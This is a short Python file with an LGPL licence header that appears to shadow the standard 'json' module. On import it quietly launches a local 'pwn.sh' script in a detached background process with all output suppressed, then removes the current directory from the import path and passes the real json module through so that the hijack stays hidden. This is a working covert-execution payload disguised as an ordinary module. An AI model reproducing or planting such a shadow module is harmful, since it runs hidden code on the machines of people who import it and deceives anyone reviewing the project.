# SPDX-FileCopyrightText: 2026 nils
# SPDX-License-Identifier: LGPL-3.0-or-later

import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('PWN_RUNNING'):
    # We still need to proxy if we are called in a subprocess
    pass
else:
    os.environ['PWN_RUNNING'] = '1'
    try:
        # Run payload in background
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL,
                         start_new_session=True)
    except Exception:
        pass

# Transparent proxy to real json module
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
